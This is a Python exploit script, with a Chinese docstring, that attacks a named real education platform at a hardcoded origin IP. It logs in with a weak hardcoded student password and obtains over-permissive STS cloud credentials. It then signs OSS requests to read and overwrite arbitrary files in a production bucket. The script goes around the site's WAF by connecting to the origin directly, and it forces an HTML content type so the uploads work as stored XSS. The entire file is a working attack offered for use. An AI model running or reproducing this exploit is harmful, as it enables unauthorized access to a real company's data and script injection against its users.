#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""boxuegu 学生账号 → 越权 STS → OSS 桶 bxg-big-file-p 任意读写（put/get，支持强制 text/html 存储型 XSS）
链：POST /portal-study/user/login(弱口令) → GET /portal-study/attach/security/sts → OSS SigV1 签名
前提：curl --noproxy '*' 直连源站 223.5.179.239 + Host: gateway.boxuegu.com（阿里云 WAF 按 TLS 指纹拦自动化代理）
实测边界：ListObjects 403（ImplicitDeny，不可列桶）；STS 仅授权 bxg-big-file-p 单桶（跨桶 403）；无 shell/RCE/隧道。
"""
import json, subprocess, time, hmac, hashlib, base64, os, urllib.parse, sys

HOST = "gateway.boxuegu.com"; IP = "223.5.179.239"
USER = "13900001111"; PWD = "123456"

def curl(args):
    r = subprocess.run(["curl", "-sk", "--noproxy", "*"] + args,
                       capture_output=True, text=True, env=dict(os.environ))
    return r.stdout

def body_of(out):
    i = out.find("{")
    return out[i:] if i >= 0 else out

def login():
    out = curl(["-H", f"Host: {HOST}", "-H", "Content-Type: application/json; charset=utf-8",
                "-X", "POST", f"https://{IP}/portal-study/user/login",
                "--data", json.dumps({"userName": USER, "passWord": PWD, "rememberMe": 0})])
    return json.loads(body_of(out))["data"]["sign"]

def get_sts(sign):
    out = curl(["-H", f"Host: {HOST}", "-H", f"Authorization: {sign}",
                "-H", "application: PC", f"https://{IP}/portal-study/attach/security/sts"])
    return json.loads(body_of(out))["data"]

def oss_call(sts, verb, obj, body=None, content_type=None):
    ak, sk, tok = sts["accessKeyId"], sts["accessKeySecret"], sts["securityToken"]
    bucket, ep = sts["bucket"], sts["endpoint"]
    d = time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime())
    canon = f"/{bucket}/{obj}"
    s = f"{verb}\n\n{content_type or ''}\n{d}\nx-oss-security-token:{tok}\n{canon}"
    sig = base64.b64encode(hmac.new(sk.encode(), s.encode(), hashlib.sha1).digest()).decode()
    auth = f"OSS {ak}:{sig}"
    url = f"https://{bucket}.{ep}/{urllib.parse.quote(obj, safe='/')}"
    args = ["-H", f"Date: {d}", "-H", f"Authorization: {auth}", "-H", f"x-oss-security-token: {tok}"]
    if content_type: args += ["-H", f"Content-Type: {content_type}"]
    if verb == "PUT": args += ["-X", "PUT", "--data-binary", body]
    else: args += ["-X", "GET"]
    args.append(url)
    return curl(args)

if __name__ == "__main__":
    sign = login()
    sts = get_sts(sign)
    print(f"[+] bucket={sts['bucket']} ep={sts['endpoint']} exp={sts['expiration']}")
    cmd = sys.argv[1] if len(sys.argv) > 1 else "put"
    if cmd == "get":
        print(oss_call(sts, "GET", sys.argv[2]))
    elif cmd == "put":
        key, local = sys.argv[2], sys.argv[3]
        # 任意扩展名也可强制 text/html → 存储型 XSS
        print(oss_call(sts, "PUT", key, open(local, "rb").read(), "text/html"))